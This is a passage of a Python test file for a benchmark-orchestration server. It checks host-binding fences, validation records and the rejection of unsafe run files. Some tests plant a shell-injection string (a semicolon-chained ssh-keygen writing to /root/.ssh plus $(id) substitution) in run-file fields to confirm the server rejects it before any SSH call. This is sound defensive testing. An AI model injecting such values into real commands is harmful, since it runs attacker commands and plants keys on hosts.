    result = await handlers["validate_benchmark"](
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {}}],
            "tags": {},
            "endpoints": [
                {
                    "type": "remotehosts",
                    "remotes": [
                        {
                            "engines": [{"role": "client"}],
                            "config": {"host_ref": "H2"},
                        }
                    ],
                }
            ],
        },
        controller_ref="H1",
        harness="crucible",
    )
    assert result["status"] == "failed"
    assert result["reason_code"] == "host_bindings_changed_during_validation"
    assert not server._validation_records


@pytest.mark.asyncio
async def test_runfile_validation_fails_if_controller_assignment_changes_during_validation(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
            },
        }
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(server, "_validation_records", {})
    original_call = benchmark_mcp.call_tool

    async def change_assignment_during_validation(name, arguments):
        result = await original_call(name, arguments)
        if name == "validate_run":
            ticket["custom_fields"]["assigned_hardware_ips"]["controller"] = (
                "changed-controller.example"
            )
        return result

    monkeypatch.setattr(benchmark_mcp, "call_tool", change_assignment_during_validation)
    result = await _benchmark_handlers_with_mcp()["validate_benchmark"](
        controller_ref="H1",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}], "tags": {}},
        harness="crucible",
    )

    assert result["status"] == "failed"
    assert result["reason_code"] == "controller_assignment_changed_during_validation"
    assert not server._validation_records


@pytest.mark.asyncio
async def test_execution_rejects_registry_change_after_validation(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = {
        "status": "executing_benchmark",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
                "H2": {"host": "client.example", "roles": ["client"]},
            },
        },
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {}}],
            "tags": {},
            "endpoints": [
                {
                    "type": "remotehosts",
                    "remotes": [
                        {
                            "engines": [{"role": "client"}],
                            "config": {"host_ref": "H2"},
                        }
                    ],
                }
            ],
        },
        controller_ref="H1",
        harness="crucible",
    )
    assert validation["status"] == "valid"
    ticket["custom_fields"]["host_bindings"]["H2"]["host"] = "changed-client.example"
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )

    result = await handlers["execute_benchmark"](
        controller_ref="H1",
        validation_id=validation["validation_id"],
        harness="crucible",
    )
    assert result["status"] == "rejected"
    assert result["reason_code"] == "host_bindings_changed"
    assert [name for name, _ in benchmark_mcp.calls] == ["validate_run"]


@pytest.mark.asyncio
async def test_execution_rechecks_registry_after_prepare_before_start(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
                "H2": {"host": "client.example", "roles": ["client"]},
            },
        }
    }
    direct_ticket = {"custom_fields": ticket["custom_fields"]}
    monkeypatch.setattr(server, "_ticket", direct_ticket)
    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {}}],
            "tags": {},
            "endpoints": [
                {
                    "type": "remotehosts",
                    "remotes": [
                        {
                            "engines": [{"role": "client"}],
                            "config": {"host_ref": "H2"},
                        }
                    ],
                }
            ],
        },
        controller_ref="H1",
        harness="crucible",
    )
    assert validation["status"] == "valid"
    original_call = benchmark_mcp.call_tool

    async def change_after_prepare(name, arguments):
        result = await original_call(name, arguments)
        if name == "prepare_run":
            ticket["custom_fields"]["host_bindings"]["H2"]["host"] = (
                "changed-client.example"
            )
        return result

    monkeypatch.setattr(benchmark_mcp, "call_tool", change_after_prepare)
    result = await handlers["execute_benchmark"](
        controller_ref="H1",
        validation_id=validation["validation_id"],
        harness="crucible",
    )
    assert result["status"] == "rejected"
    assert result["reason_code"] == "host_bindings_changed"
    assert [name for name, _ in benchmark_mcp.calls] == [
        "validate_run",
        "prepare_run",
    ]


@pytest.mark.asyncio
async def test_execution_rejects_controller_assignment_change_during_prepare(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
            },
        }
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        controller_ref="H1",
        run_file={"benchmarks": [{"name": "uperf", "mv-params": {}}], "tags": {}},
        harness="crucible",
    )
    assert validation["status"] == "valid"
    original_call = benchmark_mcp.call_tool

    async def change_assignment_after_prepare(name, arguments):
        result = await original_call(name, arguments)
        if name == "prepare_run":
            ticket["custom_fields"]["assigned_hardware_ips"]["controller"] = (
                "changed-controller.example"
            )
        return result

    monkeypatch.setattr(benchmark_mcp, "call_tool", change_assignment_after_prepare)
    result = await handlers["execute_benchmark"](
        controller_ref="H1",
        validation_id=validation["validation_id"],
        harness="crucible",
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "controller_assignment_changed"
    assert [name for name, _ in benchmark_mcp.calls] == [
        "validate_run",
        "prepare_run",
    ]


@pytest.mark.asyncio
async def test_execution_fences_correction_after_final_check_before_start(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server
    from providers.host_identity import host_bindings_fingerprint
    from state_store.store import HostBindingsChangedError

    ticket = {
        "id": "PERF-LAUNCH-FENCE-RACE",
        "status": "executing_benchmark",
        "custom_fields": {
            "directives": {"harness": "crucible"},
            "assigned_hardware_ips": {"controller": "controller.example"},
            "host_bindings": {
                "H1": {"host": "controller.example", "roles": ["controller"]},
                "H2": {"host": "client.example", "roles": ["client"]},
            },
        },
    }
    monkeypatch.setattr(server, "_ticket", {"custom_fields": ticket["custom_fields"]})
    monkeypatch.setattr(server, "_validation_records", {})

    class TestOperation:
        def __init__(self, *_args):
            self.record = {"external_ids": {}}

        async def acquire(self):
            return self.record, "acquired"

        async def peek_terminal(self):
            return None

        async def start_renewal(self, _record):
            return None

        async def transition(self, _state, _record, **kwargs):
            self.record.update(kwargs)
            return self.record

        async def terminalize(self, _record, _outcome, _descriptor):
            return True

        async def close(self):
            return None

    monkeypatch.setattr(server, "_BenchmarkOperation", TestOperation)
    monkeypatch.setattr(
        server,
        "_autoconsume_runfile_approval",
        AsyncMock(
            return_value={
                "status": "ok",
                "approval_request_id": "apr-" + "a" * 32,
                "already_consumed": True,
            }
        ),
    )

    class FenceStore:
        def __init__(self):
            self.active_launch = None
            self.correction_rejected = False

        def claim(self, launch_id, snapshot):
            assert host_bindings_fingerprint(
                ticket["custom_fields"]["host_bindings"]
            ) == host_bindings_fingerprint(snapshot["custom_fields"]["host_bindings"])
            self.active_launch = launch_id
            try:
                raise HostBindingsChangedError("registry is fenced")
            except HostBindingsChangedError:
                self.correction_rejected = True

        def release(self, launch_id):
            assert self.active_launch == launch_id
            self.active_launch = None

    fence_store = FenceStore()
    monkeypatch.setattr(
        server,
        "_claim_host_bindings_launch_fence",
        lambda _ticket_id, _validation_id, snapshot, launch_id, **kw: _async_claim(
            fence_store, snapshot, launch_id
        ),
    )
    monkeypatch.setattr(
        server,
        "_release_host_bindings_launch_fence",
        lambda _ticket_id, launch_id, **kw: _async_release(fence_store, launch_id),
    )
    handlers = _benchmark_handlers_with_mcp()
    validation = await handlers["validate_benchmark"](
        controller_ref="H1",
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {}}],
            "tags": {},
            "endpoints": [
                {
                    "type": "remotehosts",
                    "remotes": [
                        {
                            "engines": [{"role": "client"}],
                            "config": {"host_ref": "H2"},
                        }
                    ],
                }
            ],
        },
        harness="crucible",
    )
    assert validation["status"] == "valid"
    start = benchmark_mcp.call_tool

    async def assert_fenced_at_start(name, arguments):
        if name == "start_run":
            assert fence_store.active_launch is not None
            assert fence_store.correction_rejected
        return await start(name, arguments)

    monkeypatch.setattr(benchmark_mcp, "call_tool", assert_fenced_at_start)
    # Validation above ran in direct-handler mode. Promote its record into the
    # ticket manifest to model an already-persisted validation before the
    # authenticated execution call below.
    validation_record = server._validation_records[validation["validation_id"]]
    validation_record["crucible_idempotency_key"] = (
        f"{ticket['id']}:crucible:{validation['validation_id']}"
    )
    ticket["custom_fields"]["benchmark_validations"] = {
        "version": 1,
        "active_validation_id": validation["validation_id"],
        "records": {validation["validation_id"]: validation_record},
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    import agents.server_utils

    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )
    result = await handlers["execute_benchmark"](
        controller_ref="H1",
        validation_id=validation["validation_id"],
        harness="crucible",
    )
    assert result["status"] == "completed"
    assert fence_store.active_launch is None
    assert [name for name, _ in benchmark_mcp.calls].count("start_run") == 1


async def _async_claim(store, snapshot, launch_id):
    store.claim(launch_id, snapshot)
    return None


async def _async_release(store, launch_id):
    store.release(launch_id)


HOSTILE_KEY_HARNESSES = [
    "vstorm",
    "forge",
    "benchmark-runner",
    "kube-burner",
    "clusterbuster",
    "k8s-netperf",
    "zathras",
    "ioscale",
    "arcaflow-plugins",
    "arcaflow-workflows",
]


@pytest.mark.asyncio
@pytest.mark.parametrize("harness", HOSTILE_KEY_HARNESSES)
async def test_no_changes_rejects_hostile_runfiles_before_any_ssh(
    monkeypatch, harness: str
) -> None:
    """No_key harnesses interpolate runfile text into remote shell commands.

    A no_changes ticket must reject them before any SSH call or controller
    mutation, even when cli_args/paths carry shell metacharacters.
    """
    from copy import deepcopy

    import agents.benchmark.server as server
    import agents.server_utils

    hostile = "; ssh-keygen -t ed25519 -f /root/.ssh/bypass $(id) `id`"
    ticket = {
        "id": "PERF-HOSTILE",
        "status": "executing_benchmark",
        "custom_fields": {
            "directives": {
                "harness": harness,
                "ssh_key_management": "no_changes",
            }
        },
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)
    acquire = AsyncMock()
    monkeypatch.setattr(server._BenchmarkOperation, "acquire", acquire)
    before = deepcopy(ticket)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness=harness,
        run_file={
            "cli_args": ["--vms=1", hostile],
            "presets": [hostile],
            "container_image": f"quay.io/example/image{hostile}",
            "kubeconfig": f"/root/.kube/config{hostile}",
            "artifacts_dir": f"/tmp/artifacts{hostile}",
            "host_config_name": hostile,
            "config": {"injected": hostile},
            "templates": {"injected.yml": hostile},
            "vm_config": {"storage_class": hostile, "image_url": hostile},
        },
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert ssh.calls == []
    assert ticket == before
    acquire.assert_not_awaited()


@pytest.mark.asyncio
async def test_ioscale_rechecks_key_policy_before_ssh_keygen(monkeypatch) -> None:
    """A no_changes PATCH after the initial preflight must stop ioscale before
    it runs ssh-keygen, with zero SSH calls."""
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = {
        "id": "PERF-IOSCALE",
        "status": "executing_benchmark",
        "custom_fields": {"directives": {"harness": "ioscale"}},
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)
    flipped = False
    original_preflight = server._ssh_key_preflight

    async def preflight(restricted: bool, harness: str):
        nonlocal flipped
        if not restricted and not flipped:
            flipped = True
            ticket["custom_fields"]["directives"]["ssh_key_management"] = "no_changes"
        return await original_preflight(restricted, harness)

    monkeypatch.setattr(server, "_ssh_key_preflight", preflight)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="ioscale",
        run_file={},
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert ssh.calls == []


@pytest.mark.asyncio
@pytest.mark.parametrize("harness", ["vstorm", "forge", "k8s-netperf"])
async def test_non_crucible_dispatch_rechecks_key_policy_before_side_effects(
    monkeypatch, harness: str
) -> None:
    """A no_changes PATCH after the initial preflight must stop every legacy
    non-Crucible dispatch branch before it interpolates hostile runfile text."""
    import agents.benchmark.server as server
    import agents.server_utils

    hostile = "; ssh-keygen -t ed25519 -f /root/.ssh/bypass $(id) `id`"
    ticket = {
        "id": "PERF-DISPATCH-RACE",
        "status": "executing_benchmark",
        "custom_fields": {"directives": {"harness": harness}},
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils,
        "assert_ticket_active",
        AsyncMock(return_value=ticket),
    )
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)
    flipped = False
    original_preflight = server._ssh_key_preflight

    async def preflight(restricted: bool, harness_name: str):
        nonlocal flipped
        if not restricted and not flipped:
            flipped = True
            ticket["custom_fields"]["directives"]["ssh_key_management"] = "no_changes"
        return await original_preflight(restricted, harness_name)

    monkeypatch.setattr(server, "_ssh_key_preflight", preflight)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness=harness,
        run_file={
            "cli_args": ["--vms=1", hostile],
            "presets": [hostile],
            "container_image": f"quay.io/example/image{hostile}",
            "kubeconfig": f"/root/.kube/config{hostile}",
            "artifacts_dir": f"/tmp/artifacts{hostile}",
            "host_config_name": hostile,
            "config": {"injected": hostile},
            "templates": {"injected.yml": hostile},
            "vm_config": {"storage_class": hostile, "image_url": hostile},
        },
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert ssh.calls == []


@pytest.mark.asyncio
@pytest.mark.parametrize("scoped", [True, False])
async def test_zathras_execution_accepts_allowed_run_command(monkeypatch, scoped):
    import agents.benchmark.server as server
    import agents.server_utils as server_utils

    ticket = _non_crucible_ticket("PERF-ZATHRAS", "zathras")
    monkeypatch.setenv("TICKET_ID", ticket["id"] if scoped else "")
    if not scoped:
        ticket.pop("id")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(
        server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )
    _pin_non_crucible_fence(monkeypatch, server)
    skill_provider = MockSkillProvider(
        private_config={
            "zathras": {
                "execution": {
                    "controller_required": True,
                    "run_command": "/opt/zathras/bin/burden",
                    "run_file_format": "yaml_scenario",
                    "results_dir_pattern": "/tmp/results_*",
                }
            }
        }
    )
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="zathras",
        run_command="/opt/zathras/bin/burden",
        run_file={
            "scenario": {
                "global": {"test": "fio"},
                "systems": {"client": {"test": "fio"}},
            }
        },
    )

    if not scoped:
        assert result["message"] == "Benchmark launch requires a ticket."
        assert result["reason_code"] == "ticket_context_unavailable"
        assert not ssh.calls
        return
    assert result["status"] == "completed"
    assert ssh.calls
    assert any("burden" in call["command"] for call in ssh.calls)


@pytest.mark.asyncio
async def test_zathras_execution_rejects_invalid_run_command(monkeypatch):
    import agents.benchmark.server as server

    monkeypatch.setattr(
        server,
        "_ticket",
        {"custom_fields": {"directives": {"harness": "zathras"}}},
    )
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="zathras",
        run_command="arbitrary-command",
        run_file={"scenario": {"global": {}, "systems": {}}},
    )

    assert result["status"] == "rejected"
    assert "run_command rejected" in result["message"]
    assert ssh.calls == []


@pytest.mark.asyncio
async def test_crucible_execution_persists_top_level_status_identifiers(
    monkeypatch, benchmark_mcp
):
    import agents.benchmark.server as server

    class CountingOperationGuard(ReusableOperationGuard):
        external_id_transitions = 0

        async def transition(self, action: str, record: dict, **kwargs: object):
            if action == "external-id":
                CountingOperationGuard.external_id_transitions += 1
            return await super().transition(action, record, **kwargs)

    ReusableOperationGuard.records = {}
    CountingOperationGuard.external_id_transitions = 0
    benchmark_mcp.statuses = [
        {
            "state": "running",
            "result_status": "not_available",
            "cdm_run_id": "cdm-run-1",
            "rickshaw_run_id": "rickshaw-run-1",
            "run_directory": "/var/lib/crucible/run/one",
        },
        {
            "state": "completed",
            "result_status": "available",
            "cdm_run_id": "cdm-run-1",
            "rickshaw_run_id": "rickshaw-run-1",
            "run_directory": "/var/lib/crucible/run/one",
        },
    ]

    async def immediate_sleep(_delay: float) -> None:
        return None

    monkeypatch.setattr(server.asyncio, "sleep", immediate_sleep)
    monkeypatch.setattr(server, "_BenchmarkOperation", CountingOperationGuard)
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "completed"
    assert result["run_id"] == "cdm-run-1"
    assert result["cdm_run_id"] == "cdm-run-1"
    assert result["rickshaw_run_id"] == "rickshaw-run-1"
    assert result["run_path"] == "/var/lib/crucible/run/one"
    assert len(ReusableOperationGuard.records) == 1
    external_ids = next(iter(ReusableOperationGuard.records.values()))["external_ids"]
    assert external_ids["crucible_mcp_job_id"] == "mcp-job-1"
    assert external_ids["cdm_run_id"] == "cdm-run-1"
    assert external_ids["run_id"] == "cdm-run-1"
    assert external_ids["rickshaw_run_id"] == "rickshaw-run-1"
    assert external_ids["run_path"] == "/var/lib/crucible/run/one"
    assert CountingOperationGuard.external_id_transitions == 3


@pytest.mark.asyncio
async def test_crucible_execution_rejects_substituted_run_document(benchmark_mcp):
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {"changed": "1"}}],
            "tags": {},
        },
    )

    assert result["status"] == "rejected"
    assert "does not accept a runfile" in result["message"]
    assert [name for name, _ in benchmark_mcp.calls] == ["validate_run"]


@pytest.mark.asyncio
async def test_crucible_execution_rejects_legacy_validation(benchmark_mcp, monkeypatch):
    import agents.benchmark.server as server

    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]
    record = server._validation_records[validation_id]
    record["execution_transport"] = ""
    record["crucible_idempotency_key"] = ""

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "mcp_revalidation_required"
    assert [name for name, _ in benchmark_mcp.calls] == ["validate_run"]


@pytest.mark.asyncio
async def test_in_flight_legacy_cli_run_is_not_relaunched(benchmark_mcp):
    import agents.benchmark.server as server

    handlers = _benchmark_handlers_with_mcp()
    run_file = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
    }
    validation_id = "val-legacy-active"
    record = {
        "validation_id": validation_id,
        "run_file": run_file,
        "runfile_fingerprint": server._runfile_fingerprint(run_file),
        "harness": "crucible",
        "controller": "controller.example",
        "params_fingerprint": server._compute_params_fingerprint({}),
        "execution_plan_fingerprint": server._execution_plan_fingerprint({}),
        "run_command": "crucible run",
        "state": "executable",
    }
    server._validation_records[validation_id] = record
    intent_key, intent_hash, _ = server._benchmark_intent_identity(
        "external",
        validation_id,
        record,
        "controller.example",
        "crucible",
        "crucible run",
    )
    operation = server._BenchmarkOperation(intent_key, intent_hash, "legacy-worker")
    operation_record, acquisition = await operation.acquire()
    assert acquisition == "acquired"
    operation_record = await operation.transition("prepared", operation_record)
    operation_record = await operation.transition(
        "side-effect-started", operation_record
    )
    await operation.close()

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "existing_operation"
    assert result["legacy_execution"] is True
    assert result["operation_id"] == intent_key
    assert "was not relaunched" in result["message"]
    assert benchmark_mcp.calls == []


@pytest.mark.asyncio
async def test_expired_plan_handle_retry_preserves_idempotency_key(monkeypatch):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(expire_first_start=True)
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()
    run_file = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
    }
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file=run_file,
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "completed"
    starts = [arguments for name, arguments in adapter.calls if name == "start_run"]
    assert len(starts) == 2
    assert {item["idempotency_key"] for item in starts} == {
        result["crucible_idempotency_key"]
    }
    assert all(item["document"] == run_file for item in starts)
    assert [item["plan_handle"] for item in starts] == ["plan-1", "plan-2"]


@pytest.mark.asyncio
async def test_duplicate_start_returns_existing_job(monkeypatch, benchmark_mcp):
    import agents.benchmark.server as server

    ReusableOperationGuard.records = {}
    monkeypatch.setattr(
        server,
        "_BenchmarkOperation",
        ReusableOperationGuard,
    )
    handlers = _benchmark_handlers_with_mcp()
    run_file = {
        "benchmarks": [{"name": "uperf", "mv-params": {}}],
        "tags": {},
    }
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file=run_file,
            harness="crucible",
        )
    )["validation_id"]

    first = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )
    second = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert first["crucible_mcp_job_id"] == second["crucible_mcp_job_id"]
    starts = [
        arguments for name, arguments in benchmark_mcp.calls if name == "start_run"
    ]
    # The duplicate start is answered by the durable terminal replay
    # (#1425 peek): no second launch reaches Crucible — its idempotency
    # key never gets the chance to matter, matching production replay
    # semantics for completed runs.
    assert len(starts) == 1


@pytest.mark.asyncio
async def test_crucible_polling_fetches_bounded_logs(monkeypatch, benchmark_mcp):
    import agents.benchmark.server as server

    benchmark_mcp.statuses = [
        {"state": "running", "result_status": "not_available"},
        {"state": "completed", "result_status": "available"},
    ]

    async def immediate_sleep(_delay: float) -> None:
        return None

    monkeypatch.setattr(server.asyncio, "sleep", immediate_sleep)
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "completed"
    logs = [
        arguments for name, arguments in benchmark_mcp.calls if name == "get_run_logs"
    ]
    assert logs == [
        {
            "mcp_job_id": "mcp-job-1",
            "offset": 0,
            "limit": 65_536,
        }
    ]


@pytest.mark.asyncio
async def test_validate_benchmark_maps_inline_document_too_large(monkeypatch):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(validate_too_large=True)
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["validate_benchmark"](
        controller="controller.example",
        run_file={
            "benchmarks": [{"name": "uperf", "mv-params": {}}],
            "tags": {},
        },
        harness="crucible",
    )

    assert result["status"] == "failed"
    assert result["valid"] is False
    assert result["reason_code"] == "run_document_too_large"
    assert [name for name, _ in adapter.calls] == ["validate_run"]


@pytest.mark.asyncio
async def test_execute_maps_inline_document_too_large(monkeypatch):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(prepare_too_large=True)
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == "failed"
    assert result["reason_code"] == "run_document_too_large"
    assert [name for name, _ in adapter.calls if name == "start_run"] == []


@pytest.mark.asyncio
async def test_ticket_cancellation_stops_polling_without_stopping_crucible(
    monkeypatch, benchmark_mcp
):
    import agents.benchmark.server as server

    benchmark_mcp.statuses = [{"state": "running", "result_status": "not_available"}]

    async def cancel_during_first_sleep(_delay: float) -> None:
        raise asyncio.CancelledError

    monkeypatch.setattr(server.asyncio, "sleep", cancel_during_first_sleep)
    ReusableOperationGuard.records = {}
    monkeypatch.setattr(server, "_BenchmarkOperation", ReusableOperationGuard)
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    with pytest.raises(asyncio.CancelledError):
        await handlers["execute_benchmark"](
            controller="controller.example",
            validation_id=validation_id,
            harness="crucible",
        )

    assert [name for name, _ in benchmark_mcp.calls].count("get_run_status") == 1
    assert [name for name, _ in benchmark_mcp.calls].count("get_run_logs") == 1
    record = next(iter(ReusableOperationGuard.records.values()))
    descriptor = record["result_descriptor"]
    assert descriptor["reason_code"] == "ticket_cancelled_with_launch_outcome_unknown"
    assert descriptor["polling_stopped"] is True
    assert descriptor["crucible_stopped"] is False
    assert descriptor["known_external_ids"]["crucible_mcp_job_id"] == "mcp-job-1"


@pytest.mark.asyncio
async def test_crucible_run_paths_do_not_fall_back_to_ssh(monkeypatch, benchmark_mcp):
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["get_run_logs"](
        controller="controller.example",
        run_id="/var/lib/crucible/run/one",
        harness="crucible",
    )

    assert result["status"] == "error"
    assert result["reason"] == "invalid_run_id"
    assert benchmark_mcp.calls == []


@pytest.mark.asyncio
async def test_crucible_log_offset_is_forwarded_and_continued(benchmark_mcp):
    benchmark_mcp.log_responses = [
        {"text": "first page", "next_offset": 100, "complete": False},
        {"text": "second page", "next_offset": None, "complete": True},
    ]
    handlers = _benchmark_handlers_with_mcp()

    first = await handlers["get_run_logs"](
        controller="controller.example",
        run_id="mcp-job-1",
        harness="crucible",
        max_kb=1,
    )
    second = await handlers["get_run_logs"](
        controller="controller.example",
        run_id="mcp-job-1",
        harness="crucible",
        max_kb=1,
        offset=100,
    )

    assert first["offset"] == 0
    assert first["log_lines"] == "first page"
    assert first["next_offset"] == 100
    assert first["complete"] is False
    assert second["offset"] == 100
    assert second["log_lines"] == "second page"
    assert second["next_offset"] is None
    assert second["complete"] is True
    assert [arguments for name, arguments in benchmark_mcp.calls] == [
        {"mcp_job_id": "mcp-job-1", "offset": 0, "limit": 1024},
        {"mcp_job_id": "mcp-job-1", "offset": 100, "limit": 1024},
    ]


@pytest.mark.asyncio
@pytest.mark.parametrize("offset", [-1, True, "100"])
async def test_crucible_log_offset_rejects_invalid_values(benchmark_mcp, offset):
    handlers = _benchmark_handlers_with_mcp()

    result = await handlers["get_run_logs"](
        controller="controller.example",
        run_id="mcp-job-1",
        harness="crucible",
        offset=offset,
    )

    assert result["status"] == "error"
    assert result["reason"] == "invalid_offset"
    assert benchmark_mcp.calls == []


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "state,result_status,expected,reason",
    [
        ("failed", "not_available", "failed", "crucible_failed"),
